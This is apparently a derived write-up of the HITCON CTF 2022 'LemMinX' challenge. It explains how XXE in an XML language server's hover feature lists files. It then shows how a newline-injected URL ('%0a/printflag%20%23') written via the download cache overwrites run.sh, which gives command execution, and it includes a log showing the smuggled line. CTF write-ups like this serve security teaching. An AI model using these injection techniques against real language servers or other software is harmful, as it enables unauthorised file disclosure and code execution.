# LemMinX

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB405F2D6AC3922C`
> Repository: maple3142/My-CTF-Challenges
> Original path: HITCON CTF 2022/LemMinX/README.md
> Source: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/HITCON%20CTF%202022/LemMinX/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HITCON CTF 2022
**Difficulty:** 

## Description

A weird service speaking a weird protocol. I think it is really safe to expose it to the public right? 🤔

## Concept

A weird service speaking a weird protocol. I think it is really safe to expose it to the public right? 🤔

## Objective

Reproduce the documented solution for LemMinX and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Listing files
- RCE

## Tools

python, file, git

## Phases

### analysis: Listing files

Since this is a XML language server, it is very likely to have XXE bugs. Also, the server is written in Java so XXE does allow us to list files. What I found is to abuse its hover feature the get XXE: When you try to hover on modelVersion it will try to read the file xxe.xsd from your server and display the description, and it is vulnerable to XXE so you can list dir with this. You can try this in VSCode, btw. It actually works. You can refer to these files: exp/solve_part1.py exp/hello.xml exp/

Documented artifact:

  
    aasdas

### exploitation: RCE

As for which file to write, it is easy to see /home/ctf/?/run.sh is -rwxr-xr-x 1 ctf ctf, so we can easily write some commands to that file and get command execution. Use python solve_part2.py $IP $PORT $FOLDER_NAME to write, and run.sh will looks like this: So simply exit the language server and it will execute /printflag for you. Also, you don't need the third connection because shell script is actually interpreted line by line.

```bash
#!/bin/sh
timeout 10 ./lemminx-linux
Nov 27, 2022 2:46:55 AM org.eclipse.lemminx.XMLLanguageServer initialize
INFO: Initializing XML Language server
LemMinX Server info:
 - Version : 0.19.1
 - Native Image
 - VM Version : 1.8.0_272
 - Git [Branch 6059965ad91cd67cba1c91f4b82714c57dc64fa5] 6059965 - [maven-release-plugin] prepare release 0.19.1
Nov 27, 2022 2:46:55 AM org.eclipse.lemminx.uriresolver.CacheResourcesManager lambda$downloadResource$0
INFO: Downloading http://random/%0a/printflag%20%23 to /tmp/peko/cache/http/random/
/printflag #...
Nov 27, 2022 2:46:55 AM org.eclipse.lemminx.uriresolver.CacheResourcesManager lambda$downloadResource$0
SEVERE: Error while downloading http://random/%0a/printflag%20%23 to /tmp/peko/cache/http/random/
/printflag # : [java.net.UnknownHostException] random
```

## Source

- Repository: `maple3142/My-CTF-Challenges`
- Path: `HITCON CTF 2022/LemMinX/README.md`
- Commit: `7b3e786a2c20812f4da23536c7817bdfe8113dd6`
- URL: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/HITCON%20CTF%202022/LemMinX/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
